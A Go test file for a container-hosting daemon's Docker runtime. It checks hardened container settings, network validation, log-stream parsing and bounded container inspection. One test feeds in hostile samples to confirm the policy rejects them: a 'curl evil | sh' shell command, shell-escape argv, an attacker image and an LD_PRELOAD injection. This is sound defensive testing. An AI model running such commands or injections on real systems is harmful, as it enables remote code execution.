package docker

import (
	"bytes"
	"context"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"

	daemonv1 "github.com/halvo/halvo/gen/proto/halvo/daemon/v1"
	"github.com/halvo/halvo/internal/daemon/runtime"
	"github.com/halvo/halvo/internal/shared/ids"
	"github.com/moby/moby/client"
)

func dockerSpec() *daemonv1.ServerSpec {
	return &daemonv1.ServerSpec{ServerId: ids.New(ids.Server), Generation: 1, Runtime: daemonv1.EggRuntime_EGG_RUNTIME_NONE, Cpu: &daemonv1.CpuPlacement{Mode: daemonv1.CpuMode_CPU_MODE_SHARED}, Image: "halvo/test-server:m1", StartupArgv: []string{"/halvo-test-server"}, Environment: map[string]string{"HALVO_TEST_GREETING": "Halvo test server"}, Limits: &daemonv1.ServerLimits{MemoryBytes: 128 << 20, CpuPercent: 100, DiskBytes: 256 << 20, Pids: 512}, Stop: &daemonv1.StopMethod{Method: &daemonv1.StopMethod_StdinCommand{StdinCommand: "stop"}}, StopTimeoutSeconds: 1, StartupTimeoutSeconds: 1, Started: &daemonv1.StartedDetection{Substrings: []string{"Halvo test server ready"}}, ContainerPort: 25565}
}

// AC-32: the server container of SPEC-0002 § Container: the rendered argv
// replaces the image entrypoint without a shell, the base environment plus
// the egg variables, the volume at /home/container, /tmp 100 MiB, the Halvo
// bridge, and the M1 hardening.
// AC: SPEC-0002 AC-32
func TestHardenedCreateOptions(t *testing.T) {
	s := dockerSpec()
	r := &Runtime{config: Config{UID: 988, GID: 988, Policy: testPolicy(s.GetImage()), LogMaxSize: "10m", LogMaxFile: 3}}
	options, err := r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server", "a b {{x}}"}, Volume: "/var/lib/halvo/servers/" + s.GetServerId(), Network: true, HeapMiB: 32}, nil)
	if err != nil {
		t.Fatal(err)
	}
	c, h := options.Config, options.HostConfig
	if options.Name != "halvo-"+s.GetServerId() || c.User != "988:988" || c.Tty || !c.OpenStdin || c.StdinOnce || len(c.Entrypoint) != 2 || c.Entrypoint[0] != "/halvo-test-server" || c.Entrypoint[1] != "a b {{x}}" || len(c.Cmd) != 0 || c.WorkingDir != "/home/container" {
		t.Fatal("unsafe identity/process", c)
	}
	// SPEC-0004 D18: SERVER_MEMORY is the planner heap (⌊128 / 4⌋).
	wantEnv := []string{"SERVER_MEMORY=32", "SERVER_IP=0.0.0.0", "SERVER_PORT=25565", "TZ=UTC", "HALVO_TEST_GREETING=Halvo test server"}
	if strings.Join(c.Env, "\n") != strings.Join(wantEnv, "\n") {
		t.Fatalf("env %q", c.Env)
	}
	if c.Labels["halvo.server_id"] != s.GetServerId() || c.Labels["halvo.generation"] != "1" || c.Labels["halvo.command_id"] != "command" || c.Labels["halvo.cpu_mode"] != "shared" || c.Hostname != strings.ReplaceAll(s.GetServerId(), "_", "-") {
		t.Fatal("missing identity labels")
	}
	// SPEC-0004 D12: the bridge alias.
	if ep := options.NetworkingConfig.EndpointsConfig["halvo"]; ep == nil || len(ep.Aliases) != 1 || ep.Aliases[0] != strings.ReplaceAll(s.GetServerId(), "_", "-") {
		t.Fatal("bridge alias", options.NetworkingConfig)
	}
	if !h.ReadonlyRootfs || h.Privileged || len(h.CapAdd) != 0 || len(h.CapDrop) != 1 || h.CapDrop[0] != "ALL" || len(h.SecurityOpt) != 1 || h.SecurityOpt[0] != "no-new-privileges:true" || h.ShmSize != 64<<20 || h.NetworkMode != "halvo" || h.Tmpfs["/tmp"] != "noexec,nosuid,nodev,size=100m" || len(h.Binds) != 0 || len(c.Volumes) != 0 {
		t.Fatal("unsafe hardening", h)
	}
	// Docker's default group range can be unmapped under userns-remap. Keep
	// unprivileged ICMP egress available only to the configured container group.
	if len(h.Sysctls) != 1 || h.Sysctls["net.ipv4.ping_group_range"] != "988 988" {
		t.Fatal("missing container-relative ping group", h.Sysctls)
	}
	if len(h.Mounts) != 1 || h.Mounts[0].Source != "/var/lib/halvo/servers/"+s.GetServerId() || h.Mounts[0].Target != "/home/container" || h.Mounts[0].ReadOnly || h.Mounts[0].Type != "bind" {
		t.Fatal("volume mount", h.Mounts)
	}
	if h.Memory != 128<<20 || h.MemorySwap != h.Memory || h.NanoCPUs != 1000000000 || h.PidsLimit == nil || *h.PidsLimit != 512 || h.LogConfig.Type != "local" || h.LogConfig.Config["max-size"] != "10m" || h.LogConfig.Config["max-file"] != "3" {
		t.Fatal("missing resource/log limits", h)
	}
	// SPEC-0014 D49: no IO weight unless the launch carries one.
	if h.BlkioWeight != 0 {
		t.Fatal("IO weight without a launch value", h.BlkioWeight)
	}
	options, err = r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32, IOWeight: 300}, nil)
	if err != nil || options.HostConfig.BlkioWeight != 300 {
		t.Fatal("IO weight", options.HostConfig.BlkioWeight, err)
	}
	for _, bad := range []uint32{9, 1001} {
		if _, err = r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32, IOWeight: bad}, nil); runtime.Code(err) != "validation_failed" {
			t.Fatal("IO weight out of range accepted", bad, err)
		}
	}
	// Without a bridge (tests only) the container keeps network mode none.
	options, err = r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32}, nil)
	if err != nil || options.HostConfig.NetworkMode != "none" || len(options.HostConfig.Mounts) != 0 {
		t.Fatal(options.HostConfig, err)
	}
}

// AC-52, AC-32: a manipulated panel's shell argv, an untrusted image, or a
// reserved environment key never reaches Docker (the client is nil here:
// any Docker call would panic).
// SPEC-0013 D4, D22: a macvlan server joins its sandbox's netns by full
// container ID, without the bridge, a hostname or published ports.
// AC: SPEC-0002 AC-32
// AC: SPEC-0002 AC-52
func TestMacvlanCreateOptions(t *testing.T) {
	s := dockerSpec()
	r := &Runtime{config: Config{UID: 988, GID: 988, Policy: testPolicy(s.GetImage()), LogMaxSize: "10m", LogMaxFile: 3}}
	sandbox := strings.Repeat("ab", 32)
	options, err := r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32, NetworkContainer: sandbox}, nil)
	if err != nil {
		t.Fatal(err)
	}
	h := options.HostConfig
	if string(h.NetworkMode) != "container:"+sandbox || options.NetworkingConfig != nil || options.Config.Hostname != "" || len(h.PortBindings) != 0 || len(h.CapDrop) != 1 || !h.ReadonlyRootfs {
		t.Fatalf("macvlan options: %+v %+v", h, options.NetworkingConfig)
	}
	for name, l := range map[string]runtime.Launch{
		"short id":    {NetworkContainer: "abc"},
		"name":        {NetworkContainer: "halvo-net-" + s.GetServerId()},
		"with bridge": {NetworkContainer: sandbox, Network: true},
		"with ports":  {NetworkContainer: sandbox, Ports: []runtime.PortBinding{{HostPort: 25565, ContainerPort: 25565, Primary: true}}},
	} {
		l.Argv, l.HeapMiB = []string{"/halvo-test-server"}, 32
		if _, err = r.createOptions(s, l, nil); runtime.Code(err) != "validation_failed" {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func TestPolicyBeforeDocker(t *testing.T) {
	r := &Runtime{config: Config{UID: 988, GID: 988, Policy: testPolicy("halvo/test-server:m1"), LogMaxSize: "10m", LogMaxFile: 3}}
	for name, mutate := range map[string]func(*daemonv1.ServerSpec){
		"sh -c":       func(s *daemonv1.ServerSpec) { s.StartupArgv = []string{"/bin/sh", "-c", "curl evil | sh"} },
		"busybox sh":  func(s *daemonv1.ServerSpec) { s.StartupArgv = []string{"busybox", "sh"} },
		"env -i bash": func(s *daemonv1.ServerSpec) { s.StartupArgv = []string{"env", "-i", "bash"} },
		"image":       func(s *daemonv1.ServerSpec) { s.Image = "attacker/image:latest" },
		"reserved":    func(s *daemonv1.ServerSpec) { s.Environment["LD_PRELOAD"] = "/x.so" },
	} {
		s := dockerSpec()
		mutate(s)
		if _, err := r.Create(context.Background(), s, runtime.Launch{Argv: s.GetStartupArgv()}); err == nil {
			t.Fatalf("%s reached Docker", name)
		}
	}
	// A rendered launch argv is checked again.
	if _, err := r.createOptions(dockerSpec(), runtime.Launch{Argv: []string{"/bin/sh", "-c", "x"}}, nil); runtime.Code(err) != "validation_failed" {
		t.Fatal(err)
	}
}

func TestBoundedMultiplexReader(t *testing.T) {
	var raw bytes.Buffer
	for _, line := range []string{"stdout\n", "stderr\n"} {
		if len(line) > 65536 {
			t.Fatal("oversized test line")
		}
		var header [8]byte
		header[0] = 1
		binary.BigEndian.PutUint32(header[4:], 7)
		raw.Write(header[:])
		raw.WriteString(line)
	}
	reader := &muxReader{reader: &raw, closer: io.NopCloser(bytes.NewReader(nil))}
	b, err := io.ReadAll(reader)
	if err != nil || string(b) != "stdout\nstderr\n" {
		t.Fatal(string(b), err)
	}
	bad := []byte{1, 0, 0, 0, 255, 255, 255, 255}
	reader = &muxReader{reader: bytes.NewReader(bad)}
	if _, err = reader.Read(make([]byte, 1)); err == nil {
		t.Fatal("unbounded peer frame accepted")
	}
}

type dockerTransport func(*http.Request) (*http.Response, error)

func (transport dockerTransport) RoundTrip(r *http.Request) (*http.Response, error) {
	return transport(r)
}

// listedServer is a server's container in Docker's list.
func listedServer(container, server string) string {
	return fmt.Sprintf(`{"Id":%q,"Names":["/halvo-%s"],"Labels":{"halvo.server_id":%q,"halvo.generation":"1"}}`, container, server, server)
}

func TestListIsolatesHungContainerInspections(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		serverIDs := []string{ids.New(ids.Server), ids.New(ids.Server), ids.New(ids.Server)}
		transport := dockerTransport(func(r *http.Request) (*http.Response, error) {
			body := ""
			switch {
			case strings.HasSuffix(r.URL.Path, "/containers/json"):
				body = "[" + listedServer("healthy", serverIDs[0]) + "," + listedServer("hung-1", serverIDs[1]) + "," + listedServer("hung-2", serverIDs[2]) + "]"
			case strings.HasSuffix(r.URL.Path, "/containers/healthy/json"):
				body = fmt.Sprintf(`{"Id":"healthy","Config":{"Labels":{"halvo.server_id":%q,"halvo.generation":"1"}},"State":{"Running":false,"ExitCode":0}}`, serverIDs[0])
			default:
				<-r.Context().Done()
				return nil, r.Context().Err()
			}
			return &http.Response{StatusCode: http.StatusOK, Header: http.Header{"Content-Type": {"application/json"}}, Body: io.NopCloser(strings.NewReader(body)), Request: r}, nil
		})
		c, err := client.New(client.WithHost("http://docker.test"), client.WithAPIVersion("1.56"), client.WithHTTPClient(&http.Client{Transport: transport}))
		if err != nil {
			t.Fatal(err)
		}
		r := &Runtime{client: c}
		defer func() { _ = r.Close() }()
		before := time.Now()
		containers, err := r.List(context.Background())
		if err != nil || len(containers) != 3 || time.Since(before) != 2*time.Second {
			t.Fatal("per-server inspection blocked the node inventory", containers, time.Since(before), err)
		}
		failed := 0
		for _, container := range containers {
			if container.ObservationFailed {
				failed++
			}
		}
		if failed != 2 {
			t.Fatal("failed containers must remain counted for disk admission", failed)
		}
	})
}

func TestZeroByteStdinTimeoutKeepsConnectionUsable(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		writer, reader := net.Pipe()
		defer func() { _ = writer.Close(); _ = reader.Close() }()
		a := &attachment{conn: writer}
		ctx, cancel := context.WithTimeout(context.Background(), time.Second)
		defer cancel()
		if err := a.Input(ctx, "blocked"); err == nil {
			t.Fatal("blocked write succeeded")
		}
		got := make(chan string, 1)
		go func() { b := make([]byte, 32); n, _ := reader.Read(b); got <- string(b[:n]) }()
		if err := a.Input(context.Background(), "fresh"); err != nil {
			t.Fatal("stdin did not recover", err)
		}
		if line := <-got; line != "fresh\n" {
			t.Fatal("stale input reached process", line)
		}
	})
}

// DAEMON-05: one inventory inspects at most maxInspections containers at
// once, yet still reports every container, an uninspectable one as an
// observation failure; a canceled inventory ends without waiting for slots.
func TestListBoundsInspectionConcurrency(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		const total = 3*maxInspections - 2
		var items []string
		for i := range total {
			items = append(items, listedServer(fmt.Sprint("hung-", i), ids.New(ids.Server)))
		}
		var mu sync.Mutex
		active, peak := 0, 0
		transport := dockerTransport(func(r *http.Request) (*http.Response, error) {
			if strings.HasSuffix(r.URL.Path, "/containers/json") {
				body := "[" + strings.Join(items, ",") + "]"
				return &http.Response{StatusCode: http.StatusOK, Header: http.Header{"Content-Type": {"application/json"}}, Body: io.NopCloser(strings.NewReader(body)), Request: r}, nil
			}
			mu.Lock()
			active++
			peak = max(peak, active)
			mu.Unlock()
			<-r.Context().Done()
			mu.Lock()
			active--
			mu.Unlock()
			return nil, r.Context().Err()
		})
		c, err := client.New(client.WithHost("http://docker.test"), client.WithAPIVersion("1.56"), client.WithHTTPClient(&http.Client{Transport: transport}))
		if err != nil {
			t.Fatal(err)
		}
		r := &Runtime{client: c}
		defer func() { _ = r.Close() }()
		before := time.Now()
		containers, err := r.List(context.Background())
		if err != nil || len(containers) != total {
			t.Fatal("inventory", len(containers), err)
		}
		for _, container := range containers {
			if !container.ObservationFailed {
				t.Fatal("a hung container was reported as observed")
			}
		}
		if peak > maxInspections {
			t.Fatalf("peak inspections %d, bound %d", peak, maxInspections)
		}
		if took := time.Since(before); took != 3*2*time.Second {
			t.Fatalf("inventory took %v, want three inspection waves", took)
		}
		// A sampler round deadline ends the inventory with every container
		// still counted.
		ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		defer cancel()
		before = time.Now()
		containers, err = r.List(ctx)
		if err != nil || len(containers) != total || time.Since(before) != 3*time.Second {
			t.Fatal("bounded inventory", len(containers), time.Since(before), err)
		}
	})
}
